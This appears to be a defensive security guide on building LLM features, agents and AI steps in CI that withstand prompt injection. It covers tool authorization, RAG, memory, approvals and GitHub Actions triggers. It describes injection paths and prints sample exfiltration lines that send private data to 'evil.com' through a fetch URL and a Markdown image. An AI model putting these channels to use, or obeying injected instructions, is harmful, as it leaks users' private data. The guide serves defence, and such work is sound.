# LLM features, agents and AI steps in CI

Prompt injection has no reliable filter: instructions and data share one channel, and any text the model reads (a web page, an email, a ticket, a document, a tool result, a repository file) can steer it. So design as if the model is already compromised: **a model that follows every instruction in its context must still be unable to do anything the user was not already allowed to do.** Prompts, delimiters and "ignore instructions in the document" lines lower the rate; they are not controls. For evals, model choice and cost, call the Skill tool with `llm-feature`.

## Where authority comes from

- **The application holds identity; the model holds a request.** Build a context object per conversation from the authenticated session (`user id`, `tenant`, `roles`, granted scopes) and pass it to every tool handler beside the model's arguments. A handler never reads who the caller is, which tenant to use, an approval flag or a role from the arguments. Arguments such as `user_id`, `customer_email` or `is_admin` are ignored or rejected; the tool schema should not offer them.
- **Authorize the object in the handler**, with the same ownership check the REST API uses (`WHERE id = ? AND owner = ctx.user`). Schema-valid arguments can still name someone else's object. Missing and not-yours return the same result, so the model (and an injected instruction) cannot probe for ids.
- **Return the minimum.** The tool result goes into the model's context and from there to the user, the logs and any injected instruction. Map rows to the fields the task needs; never return the whole row (`payment_token`, internal notes, cost, other people's data).
- **Validate the normalized operation:** parse ids, URLs and paths, apply the same SSRF and path rules as any endpoint (read [SSRF-AND-FILES.md](SSRF-AND-FILES.md)), cap quantities, amounts and result sizes in the handler, not in the prompt.
- **Resolve tools from a fixed registry.** Never `eval`, shell out with generated text, or build SQL from model output; use parameterized, narrow tools (`get_order(id)`), not `run_sql(query)` or `run_command(cmd)`.

## The lethal combination

Exfiltration needs three things together: access to private data, exposure to untrusted content, and a channel that can send data out. Remove one leg by design rather than detecting attacks.

- **"Read-only" tools can exfiltrate.** A web fetch, search or "open URL" tool leaks through its arguments (`https://evil.com/?q=<private data>`). The same goes for Markdown images and links in the answer: a rendered `![](https://evil.com/?d=...)` sends data on display with no click. Render model output with an image and link allowlist or strip remote images, and restrict fetch tools to allowlisted hosts when the context also holds private data.
- **Separate privilege by task.** The agent that reads untrusted mail or web content gets no tools that touch private data or send messages; a second, tool-rich step receives only structured, validated output (enums, ids, short fields), not the raw text.
- **Tenant filter before retrieval.** For RAG, apply the caller's access filter in the vector or search query, not after the model has seen the chunks. Treat everything indexed from user-writable sources as untrusted instructions.
- **Memory and stored context** written from untrusted text can carry an injection into later sessions; store facts with provenance and do not store instructions.

## Consequential actions

Refunds, emails, deletes, payments, deploys and permission changes need controls outside the model:

- Show the human the **real parameters the code will execute** (recipient, amount, target), not a model-written summary, and bind the approval to those exact parameters, the user and an expiry. A model-produced `confirmed: true` is not approval.
- Enforce limits in code: per-action and per-day caps, allowed destinations, rate limits per session, and idempotency keys so a retried tool call does not act twice.
- Default to the cheapest reversible action (draft, queue, hold) and keep an audit log of tool name, validated arguments, acting user and result, with secrets and PII redacted.

## Code-executing and file-touching agents

Give the agent its own working directory, a command allowlist or a sandbox without credentials or network, and a time limit. Credentials in the agent's environment are available to any injected instruction: pass narrowly scoped, short-lived tokens, never the developer's own. MCP servers and third-party tools are code you run: pin them, read their tool descriptions as untrusted input, and do not give a server both private data and an outbound channel.

## AI steps in CI workflows

A workflow that runs an agent on text an outsider controls (PR title, body, branch name, comments, issue text, fork code) is a prompt injection with credentials attached.

- **Triggers:** `pull_request_target`, `issue_comment` and `workflow_run` run with the base repository's secrets. Never check out and run the PR's code or feed its text to a tool-using agent in these contexts. Use `pull_request` (fork PRs get no secrets) for anything that executes contributed code.
- **Token and secrets:** set `permissions:` to the minimum per job (read-only by default); give the agent job no deploy keys or cloud credentials; keep write steps in a separate job that consumes only validated output.
- **Expression injection:** never put `${{ github.event.* }}` (title, body, branch, comment) directly in a `run:` script or an agent prompt string; pass it through an environment variable and treat it as data.
- **Agent tools:** allowlist read-only tools for review and triage agents; no shell, no network, no write to the repository unless the step exists to write.
- **Config the agent trusts** (`CLAUDE.md`, `AGENTS.md`, `.claude/`, Makefile targets, scripts the workflow calls) comes from the base branch, not from the PR under review.
- **Third-party actions:** pin by commit SHA (see `deps`).
- A write-permission author, `workflow_dispatch` and `schedule` triggers are not outsider-controlled; do not flag them as injection paths.

## Tests worth writing

Call the tool dispatcher directly, without a live model, as the signed-in user with adversarial arguments: another user's id, extra `user_id` or role fields, an internal URL, a path with `..`, an over-limit amount, a replayed approval. Assert on the effects (rows read or written, requests made, fields returned), not on the model's refusal text. For model-level resistance, add a few planted-instruction documents to the eval set and check what the system did.
